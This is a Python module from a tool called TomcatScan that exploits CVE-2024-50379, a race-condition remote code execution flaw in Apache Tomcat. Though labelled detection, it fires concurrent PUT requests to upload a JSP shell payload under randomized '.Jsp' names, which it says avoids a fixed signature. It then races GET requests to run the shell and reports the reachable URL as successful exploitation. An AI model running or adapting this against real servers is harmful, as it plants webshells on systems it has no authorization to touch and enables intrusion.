# -*- coding: utf-8 -*-
# @File    : cve_2024_50379.py
# @Project : TomcatScan
"""CVE-2024-50379：Apache Tomcat 条件竞争致远程代码执行漏洞检测。"""

import logging
import secrets
import ssl
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse

import requests
import urllib3
from colorama import Fore, Style

from common.common import get_shell_content

ssl._create_default_https_context = ssl._create_unverified_context
# 忽略HTTPS请求中的不安全请求警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 配置日志格式，输出INFO级别及以上的日志消息
logging.basicConfig(level=logging.INFO, format='%(message)s')
logger = logging.getLogger()

CVE_ID = "CVE-2024-50379"
UPLOAD_NAME_COUNT = 2                # 每轮竞争使用的随机上传文件名数量
RACE_ROUNDS = 100                     # 每个协议下的竞争轮数
MAX_WORKERS = 64                      # 并发请求线程上限
REQUEST_TIMEOUT = 3                   # 单次请求超时时间（秒）


def _generate_upload_names(count=UPLOAD_NAME_COUNT):
    """
    每次检测随机生成若干个 8 位十六进制文件名，避免固定文件名暴露特征。

    参数:
        count (int): 生成的文件名数量

    返回:
        tuple[str, ...]: 形如 1a2b3c4d.Jsp 的随机文件名
    """
    return tuple(f"{secrets.token_hex(4)}.Jsp" for _ in range(count))


def _build_base_urls(url, config):
    """
    根据输入 URL 与配置生成待检测的协议基地址列表。

    参数:
        url (str): 目标 URL（可带或不带协议头）
        config (dict): 全局配置

    返回:
        list[str]: 形如 http://host:port 的基地址列表
    """
    raw = (url or "").strip()
    if not raw:
        return []
    if "://" not in raw:
        raw = "http://" + raw
    parsed = urlparse(raw)
    if not parsed.hostname:
        return []
    netloc = parsed.netloc
    try:
        explicit_port = parsed.port
    except ValueError:
        return []
    # URL 未显式指定端口时，使用配置中的 CVE-2024-50379.port
    if explicit_port is None:
        port = (config.get(CVE_ID) or {}).get("port")
        if port:
            netloc = f"{parsed.hostname}:{port}"
    schemes = [parsed.scheme] if parsed.scheme in ("http", "https") else ["http", "https"]
    return [f"{scheme}://{netloc}" for scheme in schemes]


def _race_rounds(base_url, payload, headers_put, headers_get):
    """
    在单个基地址上循环发起 PUT/GET 竞争请求。

    参数:
        base_url (str): 目标基地址，如 http://127.0.0.1:8080
        payload (str): 上传的 JSP 内容
        headers_put (dict): PUT 请求头
        headers_get (dict): GET 请求头

    返回:
        str | None: 成功访问到上传文件的 URL，未命中返回 None
    """
    upload_names = _generate_upload_names()
    target_urls = [f"{base_url}/{name}" for name in upload_names]
    logger.info(f"{Fore.CYAN}[*] {CVE_ID} 随机上传文件名: {', '.join(upload_names)}，目标地址: {base_url}{Style.RESET_ALL}")

    def do_put(target):
        try:
            response = requests.put(target, data=payload, headers=headers_put,
                                    verify=False, timeout=REQUEST_TIMEOUT)
            return response.status_code, target, "PUT"
        except requests.exceptions.RequestException:
            return None, target, "PUT"

    def do_get(target):
        try:
            response = requests.get(target, headers=headers_get,
                                    verify=False, timeout=REQUEST_TIMEOUT)
            return response.status_code, target, "GET"
        except requests.exceptions.RequestException:
            return None, target, "GET"

    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        for _ in range(RACE_ROUNDS):
            futures = []
            # 先提交 PUT，再提交 GET，尽可能压缩上传与访问之间的时间差
            futures.extend(executor.submit(do_put, target) for target in target_urls)
            futures.extend(executor.submit(do_get, target) for target in target_urls)
            for future in as_completed(futures):
                status, target, method = future.result()
                if method == "GET" and status in (200, 201):
                    # 仅当上传后的 JSP 能被成功访问时才判定为利用成功
                    for pending in futures:
                        pending.cancel()
                    return target
    return None


def check_cve_2024_50379(url, config):
    """
    检测目标是否存在 CVE-2024-50379 条件竞争漏洞。

    参数:
        url (str): 目标 URL
        config (dict): 全局配置

    返回:
        tuple: (是否成功, 漏洞类型, 利用成功的 URL)
    """
    cve_config = config.get(CVE_ID) or {}
    if not cve_config.get("enabled", True):
        logger.info(f"{Fore.YELLOW}[-] 已跳过 {CVE_ID} 检测（配置中已关闭）{Style.RESET_ALL}")
        return False, None, None

    # 从配置字典中获取内嵌的 shell 载荷内容并校验非空
    payload = get_shell_content(config)
    if not payload:
        logger.error(f"[-] 未读取到 shell 载荷，跳过 {CVE_ID} 检测")
        return False, None, None

    headers_put = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
                      "Chrome/41.0.2227.0 Safari/537.36",
        "Content-Type": "application/json"
    }
    headers_get = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
                      "Chrome/41.0.2227.0 Safari/537.36"
    }

    for base_url in _build_base_urls(url, config):
        logger.info(f"{Fore.GREEN}[+] 检查 {CVE_ID}: {base_url} ...")
        hit_url = _race_rounds(base_url, payload, headers_put, headers_get)
        if hit_url:
            logger.info(f"{Fore.GREEN}[+] 成功: Apache Tomcat {CVE_ID} 漏洞利用方式:{hit_url}")
            return True, CVE_ID, hit_url

    logger.warning(f"{Fore.YELLOW}[-] 失败: {CVE_ID} 漏洞 Not Found: {url}{Style.RESET_ALL}")
    return False, None, None
